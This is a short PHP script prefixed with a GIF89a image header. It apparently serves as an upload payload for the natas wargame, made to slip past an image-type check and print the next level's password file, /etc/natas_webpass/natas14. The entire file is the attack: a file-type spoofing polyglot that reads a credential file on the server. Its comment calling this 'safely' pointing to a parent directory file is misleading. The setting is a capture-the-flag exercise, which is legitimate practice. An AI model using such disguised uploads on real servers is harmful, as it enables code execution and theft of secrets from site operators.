GIF89a
<?php
// Safely points to the parent directory file
$filePath = '/etc/natas_webpass/natas14';

if (file_exists($filePath)) {
    readfile($filePath);
} else {
    echo "File not found.";
}
?>